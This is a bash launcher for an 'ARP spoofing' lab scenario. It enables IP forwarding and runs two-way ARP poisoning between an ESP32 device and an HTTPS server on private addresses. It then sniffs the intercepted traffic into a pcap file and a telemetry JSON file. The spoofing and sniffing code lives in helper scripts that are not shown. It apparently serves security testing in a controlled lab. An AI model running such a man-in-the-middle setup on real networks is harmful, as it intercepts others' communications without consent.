
#!/usr/bin/env bash
set -Eeuo pipefail

# ==========================================
# SCENARIO 2 CONFIGURATION
# ==========================================

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"

IFACE="${IFACE:-eth0}"

# Correct network topology
ESP_IP="${ESP_IP:-192.168.190.44}"
SERVER_IP="${SERVER_IP:-192.168.190.15}"

# HTTPS server endpoint
SERVER_URL="${SERVER_URL:-https://192.168.190.15:8443}"

DEVICE_ID="${DEVICE_ID:-1}"

DURATION="${DURATION:-20}"
START_NOTIFIER="${START_NOTIFIER:-0}"

OUT_JSON="$SCRIPT_DIR/captured_telemetry.json"
OUT_PCAP="$SCRIPT_DIR/scenario2.pcap"

# ==========================================
# CHECK PERMISSIONS
# ==========================================

if [ "$EUID" -ne 0 ]; then
    echo "[!] Please run with sudo:"
    echo "sudo bash run_scenario2.sh"
    exit 1
fi

# ==========================================
# PYTHON ENVIRONMENT
# ==========================================

PYTHON_BIN="$SCRIPT_DIR/venv/bin/python3"

if [ ! -x "$PYTHON_BIN" ]; then
    PYTHON_BIN="$(command -v python3)"
fi

if [ -z "$PYTHON_BIN" ]; then
    echo "[!] Python3 not found."
    exit 1
fi

echo "[*] Python: $PYTHON_BIN"

# ==========================================
# CHECK FILES
# ==========================================

for file in arp_spoof.py mitm_sniffer.py; do
    if [ ! -f "$SCRIPT_DIR/$file" ]; then
        echo "[!] Missing file: $file"
        exit 1
    fi
done

if [ "$START_NOTIFIER" = "1" ] &&
   [ ! -f "$SCRIPT_DIR/notify_arp.py" ]; then
    echo "[!] notify_arp.py not found."
    exit 1
fi

if ! ip link show "$IFACE" >/dev/null 2>&1; then
    echo "[!] Interface $IFACE does not exist."
    exit 1
fi

# ==========================================
# PROCESS MANAGEMENT
# ==========================================

P1=""
P2=""
P3=""

OLD_FORWARD="$(sysctl -n net.ipv4.ip_forward)"

cleanup() {
    echo ""
    echo "[*] Cleaning up..."

    for pid in "$P1" "$P2" "$P3"; do
        if [ -n "$pid" ]; then
            kill "$pid" 2>/dev/null || true
        fi
    done

    for pid in "$P1" "$P2" "$P3"; do
        if [ -n "$pid" ]; then
            wait "$pid" 2>/dev/null || true
        fi
    done

    sysctl -w "net.ipv4.ip_forward=$OLD_FORWARD" >/dev/null

    echo "[*] IP forwarding restored to $OLD_FORWARD"
    echo "[*] Cleanup completed."
}

trap cleanup EXIT
trap 'exit 130' INT
trap 'exit 143' TERM

# ==========================================
# DISPLAY CONFIGURATION
# ==========================================

echo "=========================================="
echo "        SCENARIO 2: ARP SPOOFING"
echo "=========================================="

echo "[*] Interface: $IFACE"
echo "[*] ESP32:     $ESP_IP"
echo "[*] Server:    $SERVER_IP"
echo "[*] Protocol:  HTTPS"
echo "[*] HTTPS URL: $SERVER_URL"
echo "[*] Duration:  $DURATION seconds"

# ==========================================
# ENABLE IP FORWARDING
# ==========================================

echo ""
echo "[*] Enable IP forwarding"

sysctl -w net.ipv4.ip_forward=1 >/dev/null

# ==========================================
# START ARP SPOOFING
# ==========================================

echo "[*] Start ARP spoofing in controlled lab"

"$PYTHON_BIN" "$SCRIPT_DIR/arp_spoof.py" \
    "$IFACE" "$ESP_IP" "$SERVER_IP" &
P1=$!

"$PYTHON_BIN" "$SCRIPT_DIR/arp_spoof.py" \
    "$IFACE" "$SERVER_IP" "$ESP_IP" &
P2=$!

# ==========================================
# OPTIONAL NOTIFIER
# ==========================================

if [ "$START_NOTIFIER" = "1" ]; then
    echo "[*] Start ARP notifier"

    "$PYTHON_BIN" "$SCRIPT_DIR/notify_arp.py" \
        "$SERVER_URL" "$ESP_IP:$DEVICE_ID" &
    P3=$!
fi

# ==========================================
# WAIT FOR LAB SETUP
# ==========================================

sleep 4

# ==========================================
# CAPTURE TRAFFIC
# ==========================================

echo ""
echo "[*] Start traffic capture"
echo "[*] Capturing HTTPS traffic on TCP port 8443"

"$PYTHON_BIN" "$SCRIPT_DIR/mitm_sniffer.py" \
    "$IFACE" \
    "$DURATION" \
    "$OUT_PCAP" \
    "$OUT_JSON"

# ==========================================
# VERIFY OUTPUT
# ==========================================

echo ""
echo "=========================================="
echo "             OUTPUT CHECK"
echo "=========================================="

if [ -f "$OUT_PCAP" ]; then
    echo "[+] PCAP created:"
    ls -lh "$OUT_PCAP"
else
    echo "[!] PCAP was not created."
fi

if [ -f "$OUT_JSON" ]; then
    echo "[+] JSON created:"
    ls -lh "$OUT_JSON"
else
    echo "[!] JSON was not created."
fi

echo ""
echo "[*] Scenario 2 completed."
